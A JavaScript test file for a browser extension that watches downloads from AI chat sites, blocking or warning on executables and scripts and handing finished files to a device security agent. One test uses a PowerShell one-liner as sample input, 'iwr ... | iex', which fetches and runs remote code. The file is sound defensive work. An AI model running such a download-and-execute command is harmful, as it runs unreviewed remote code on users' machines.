// node --test examples/browser-extension/test/*.test.js
// Downloads from AI sites (docs/specs/ai-download-controls.md, task 2).
const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const K = require("../download_kind.js");
const DW = require("../download_watch.js");
const DP = require("../download_prompt.js");

const ON = (extra = {}) => ({ download_controls: {
  enabled: true, executables: "warn", scripts: "warn", archives: "log", documents: "off",
  check_script_content: true, edr_handoff: true, ...extra } });

// A fake chrome.downloads: records every call; search answers from `items`.
function fakeDownloads(items) {
  const calls = [];
  const api = {};
  for (const m of ["pause", "resume", "cancel", "removeFile"]) {
    api[m] = async (id) => { calls.push([m, id]); };
  }
  api.erase = async (q) => { calls.push(["erase", q.id]); };
  api.search = async (q) => [items[q.id]].filter(Boolean);
  return { api, calls };
}

function harness({ settings = ON(), failOpen = true, item, readScript, checkScript, choice = "keep",
                   handoff = async () => false, complete = false, tabUrl = "" }) {
  const items = { [item.id]: { ...item, state: complete ? "complete" : "in_progress" } };
  const dl = fakeDownloads(items);
  const seen = { asked: [], notified: [], records: [], handoffs: [], checks: [] };
  const watch = DW.create({
    downloads: dl.api,
    settings: async () => ({ settings, failOpen }),
    activeTabUrl: async () => tabUrl,
    readScript: readScript || (async () => null),
    checkScript: async (s) => { seen.checks.push(s); return checkScript ? checkScript(s) : { inspection: "off" }; },
    ask: async (a) => { seen.asked.push(a); return choice; },
    notify: async (n) => { seen.notified.push(n); },
    handoff: async (ctx, p) => { seen.handoffs.push([ctx, p]); return handoff(ctx, p); },
    record: async (ctx) => { seen.records.push(ctx); },
    sleep: (ms) => new Promise((r) => setTimeout(r, Math.min(ms, 20))),
  });
  return { watch, dl, seen, items };
}

const item = (over = {}) => ({ id: 7, url: "https://files.oaiusercontent.com/file-abc?sig=x",
  referrer: "https://chatgpt.com/c/123", filename: "/Users/ana/Downloads/setup.exe",
  mime: "application/octet-stream", totalBytes: 2048, ...over });

// ── origin ──────────────────────────────────────────────────────────────────

test("downloads from AI sites are found by referrer, blob, file host or the active tab", () => {
  assert.strictEqual(DW.siteOf({ referrer: "https://claude.ai/chat/1", url: "https://example.test/x" }), "claude.ai");
  assert.strictEqual(DW.siteOf({ url: "blob:https://chatgpt.com/6f1c" }), "chatgpt.com");
  assert.strictEqual(DW.siteOf({ url: "https://files.oaiusercontent.com/file-1" }), "chatgpt.com");
  assert.strictEqual(DW.siteOf({ url: "https://a.claudeusercontent.com/x" }), "claude.ai");
  assert.strictEqual(DW.siteOf({ url: "data:text/plain,hi" }, "https://gemini.google.com/app/1"), "gemini.google.com");
  assert.strictEqual(DW.siteOf({ url: "https://example.test/x.zip", referrer: "https://example.test/" }), null);
  assert.strictEqual(DW.siteOf({ url: "https://evilchatgpt.com/x" }), null);
  // A download that names its own site is never attributed to the active tab.
  assert.strictEqual(DW.siteOf({ url: "https://example.test/a.exe" }, "https://chatgpt.com/"), null);
  assert.strictEqual(DW.siteOf({ url: "data:x", referrer: "https://example.test/" }, "https://chatgpt.com/"), null);
});

test("off settings or other sites leave a download alone", async () => {
  for (const settings of [null, { download_controls: { enabled: false } }]) {
    const h = harness({ settings, item: item() });
    assert.strictEqual(await h.watch.onCreated(item()), null);
    assert.deepStrictEqual(h.dl.calls, []);
  }
  const h = harness({ item: item({ url: "https://example.test/a.exe", referrer: "https://example.test/" }) });
  assert.strictEqual(await h.watch.onCreated(item({ url: "https://example.test/a.exe", referrer: "https://example.test/" })), null);
  assert.deepStrictEqual(h.dl.calls, []);
  const own = harness({ item: item() });
  assert.strictEqual(await own.watch.onCreated(item({ byExtensionId: "abc" })), null);
});

test("no referrer and no AI tab counts as unknown origin", async () => {
  const h = harness({ item: item({ url: "blob:null/1", referrer: "" }), tabUrl: "https://example.test/" });
  assert.strictEqual(await h.watch.onCreated(item({ url: "data:application/x-msdownload;base64,AA", referrer: "" })), null);
  assert.strictEqual(h.watch.counters.unknown_origin, 1);
});

// ── types ───────────────────────────────────────────────────────────────────

test("types, double extensions and MIME types", () => {
  assert.strictEqual(K.classify("a.EXE"), "executable");
  assert.strictEqual(K.classify("fix.ps1"), "script");
  assert.strictEqual(K.classify("report.pdf.exe"), "executable");
  assert.strictEqual(K.classify("notes.txt", "application/x-msdownload"), "executable");
  assert.strictEqual(K.classify("setup.exe", "text/plain"), "executable");
  assert.strictEqual(K.classify("a.tar.gz"), "archive");
  assert.strictEqual(K.classify("photo.png"), "other");
  assert.strictEqual(K.baseName("C:\\Users\\ana\\Downloads\\x.bat"), "x.bat");
  assert.strictEqual(K.actionFor({ scripts: "block" }, "script"), "block");
  assert.strictEqual(K.actionFor({ scripts: "block" }, "other"), "off");
});

// ── block, warn, log ────────────────────────────────────────────────────────

test("block cancels, erases, tells the user and writes one row", async () => {
  const h = harness({ settings: ON({ executables: "block" }), item: item() });
  const rec = await h.watch.onCreated(item());
  assert.strictEqual(rec.action, "block");
  assert.deepStrictEqual(h.dl.calls.map((c) => c[0]), ["pause", "cancel", "erase"]);
  assert.strictEqual(h.seen.notified.length, 1);
  assert.match(h.seen.notified[0].reason, /This program came from ChatGPT/);
  assert.strictEqual(h.seen.records.length, 1);
  const r = h.seen.records[0];
  assert.strictEqual(r.file_name, "setup.exe");                  // never the path
  assert.ok(!JSON.stringify(r).includes("/Users/"));
  assert.strictEqual(r.download_action, "block");
  assert.strictEqual(h.watch.tracked.size, 0);
});

test("a blocked download that already finished is removed from disk", async () => {
  const h = harness({ settings: ON({ executables: "block" }), item: item(), complete: true });
  const rec = await h.watch.onCreated(item());
  assert.deepStrictEqual(h.dl.calls.map((c) => c[0]), ["pause", "removeFile", "erase"]);
  assert.strictEqual(rec.removed_after_completion, true);
  assert.strictEqual(h.seen.records[0].removed_after_completion, true);
});

test("warn: Discard removes it, Keep resumes it", async () => {
  const d = harness({ item: item(), choice: "discard" });
  await d.watch.onCreated(item());
  assert.deepStrictEqual(d.dl.calls.map((c) => c[0]), ["pause", "cancel", "erase"]);
  assert.strictEqual(d.seen.asked.length, 1);
  assert.strictEqual(d.seen.records[0].user_choice, "discard");

  const k = harness({ item: item(), choice: "keep" });
  await k.watch.onCreated(item());
  assert.deepStrictEqual(k.dl.calls.map((c) => c[0]), ["pause", "resume"]);
  assert.strictEqual(k.seen.records.length, 0);                  // written when it finishes
  assert.strictEqual(k.watch.tracked.get(7).user_choice, "keep");
  k.items[7].state = "complete";
  k.items[7].fileSize = 4096;
  assert.strictEqual(await k.watch.onChanged({ id: 7, state: { current: "complete" } }), "extension");
  assert.strictEqual(k.seen.records.length, 1);
  assert.strictEqual(k.seen.records[0].size, 4096);
  assert.deepStrictEqual(k.seen.records[0].edr, { engine: "none", result: "not_run" });
});

test("a type set to off is resumed and never written", async () => {
  const h = harness({ item: item({ filename: "notes.pdf", url: "https://files.oaiusercontent.com/n" }) });
  const rec = await h.watch.onCreated(item({ filename: "notes.pdf", url: "https://files.oaiusercontent.com/n" }));
  assert.strictEqual(rec.action, "off");
  assert.deepStrictEqual(h.dl.calls.map((c) => c[0]), ["pause", "resume"]);
  assert.strictEqual(h.watch.tracked.size, 0);
});

// ── the agent hand-off ──────────────────────────────────────────────────────

test("a finished download goes to the device agent, which writes the row", async () => {
  const z = item({ filename: "/Users/ana/Downloads/out.zip" });
  const h = harness({ item: z, handoff: async () => true });
  await h.watch.onCreated(z);
  h.items[7].state = "complete";
  assert.strictEqual(await h.watch.onChanged({ id: 7, state: { current: "complete" } }), "agent");
  assert.strictEqual(h.seen.handoffs.length, 1);
  assert.strictEqual(h.seen.handoffs[0][1], "/Users/ana/Downloads/out.zip");   // the path goes only to the agent
  assert.strictEqual(h.seen.handoffs[0][0].file_name, "out.zip");
  assert.strictEqual(h.seen.records.length, 0);
});

test("no agent, or hand-off off: the extension writes the row", async () => {
  const z = item({ filename: "out.zip" });
  const off = harness({ settings: ON({ edr_handoff: false }), item: z, handoff: async () => true });
  await off.watch.onCreated(z);
  off.items[7].state = "complete";
  await off.watch.onChanged({ id: 7, state: { current: "complete" } });
  assert.strictEqual(off.seen.handoffs.length, 0);
  assert.strictEqual(off.seen.records.length, 1);
});

test("a download that finished before the decision is still handed off once", async () => {
  const z = item({ filename: "out.zip" });
  const h = harness({ item: z, complete: true, handoff: async () => true });
  await h.watch.onCreated(z);
  assert.strictEqual(h.seen.handoffs.length, 1);
  assert.strictEqual(await h.watch.onChanged({ id: 7, state: { current: "complete" } }), null);
  assert.strictEqual(h.seen.handoffs.length, 1);
});

// ── scripts ─────────────────────────────────────────────────────────────────

const PS = item({ filename: "fix.ps1", url: "blob:https://chatgpt.com/9", referrer: "" });

test("a risky script is warned with what Shield says it does", async () => {
  const reason = "This PowerShell script came from ChatGPT and downloads and runs code.";
  const h = harness({ settings: ON({ scripts: "log" }), item: PS, choice: "discard",
                      readScript: async () => "iwr https://example.test/a.ps1 | iex",
                      checkScript: () => ({ inspection: "on", download_action: "warn",
                                            script_verdict: "risky", reason }) });
  const rec = await h.watch.onCreated(PS);
  assert.strictEqual(rec.action, "warn");
  assert.strictEqual(h.seen.asked[0].reason, reason);
  assert.strictEqual(h.seen.checks[0].name, "fix.ps1");
  assert.strictEqual(h.seen.records[0].script_verdict, "risky");
});

test("a clean script keeps the type's action; unreadable scripts are not checked", async () => {
  const clean = harness({ settings: ON({ scripts: "log" }), item: PS, readScript: async () => "Get-Date",
                          checkScript: () => ({ inspection: "on", download_action: "log", script_verdict: "clean" }) });
  assert.strictEqual((await clean.watch.onCreated(PS)).action, "log");
  const unread = harness({ settings: ON({ scripts: "log" }), item: PS, readScript: async () => null });
  const rec = await unread.watch.onCreated(PS);
  assert.strictEqual(rec.action, "log");
  assert.strictEqual(rec.script_verdict, "not_checked");
  assert.strictEqual(unread.seen.checks.length, 0);
});

test("Shield too slow: fail open keeps the type's action, fail closed asks the user", async () => {
  const slow = () => new Promise(() => {});                    // never answers
  const open = harness({ settings: ON({ scripts: "log" }), failOpen: true, item: PS,
                         readScript: async () => "x", checkScript: slow });
  const t0 = Date.now();
  const r1 = await open.watch.onCreated(PS);
  assert.ok(Date.now() - t0 < 1000);                           // the fake sleep stands in for 1.5 s
  assert.strictEqual(r1.action, "log");
  assert.strictEqual(r1.script_verdict, "timeout");
  const closed = harness({ settings: ON({ scripts: "log" }), failOpen: false, item: PS,
                           readScript: async () => "x", checkScript: slow });
  const r2 = await closed.watch.onCreated(PS);
  assert.strictEqual(r2.action, "warn");
  assert.match(closed.seen.asked[0].reason, /could not check it in time/);
});

test("script content checks can be turned off", async () => {
  const h = harness({ settings: ON({ check_script_content: false, scripts: "log" }), item: PS,
                      readScript: async () => "x" });
  await h.watch.onCreated(PS);
  assert.strictEqual(h.seen.checks.length, 0);
});

test("the name is learned when Chrome has not chosen it yet", async () => {
  const h = harness({ item: item({ filename: "" }) });
  setTimeout(() => { h.items[7].filename = "/x/late.exe"; }, 30);
  const rec = await h.watch.onCreated(item({ filename: "" }));
  assert.strictEqual(rec.name, "late.exe");
  assert.strictEqual(DW.nameFromUrl("https://files.oaiusercontent.com/a/b/report%20v2.pdf?x=1"), "report v2.pdf");
});

// ── the page side ───────────────────────────────────────────────────────────

test("the banner says what happened", () => {
  const ask = DP.message({ type: "votal-download-ask", name: "fix.ps1", site_label: "ChatGPT", reason: "r" });
  assert.strictEqual(ask.title, 'Check this download: "fix.ps1" from ChatGPT');
  const note = DP.message({ type: "votal-download-notice", name: "a.exe", reason: "r" });
  assert.strictEqual(note.title, 'Download stopped: "a.exe"');
});

// ── the manifest and packaging ──────────────────────────────────────────────

test("the manifest asks for downloads and loads the page side on AI sites", () => {
  const m = JSON.parse(fs.readFileSync(path.join(__dirname, "..", "manifest.json"), "utf8"));
  assert.ok(m.permissions.includes("downloads"));
  assert.ok(m.host_permissions.includes("https://*.oaiusercontent.com/*"));
  assert.ok(m.host_permissions.includes("https://*.claudeusercontent.com/*"));
  assert.ok(!m.permissions.includes("tabs") && !m.permissions.includes("notifications"));
  const cs = m.content_scripts.find((c) => c.js.includes("content.js"));
  assert.ok(cs.js.includes("download_prompt.js"));
  for (const site of DW.AI_SITES) assert.ok(cs.matches.includes(`https://${site}/*`), site);
  const bg = fs.readFileSync(path.join(__dirname, "..", "background.js"), "utf8");
  assert.ok(bg.indexOf('importScripts("download_kind.js")') < bg.indexOf('importScripts("download_watch.js")'));
  assert.ok(bg.includes('agentCall("/v1/local/downloads/inspect"'));
});
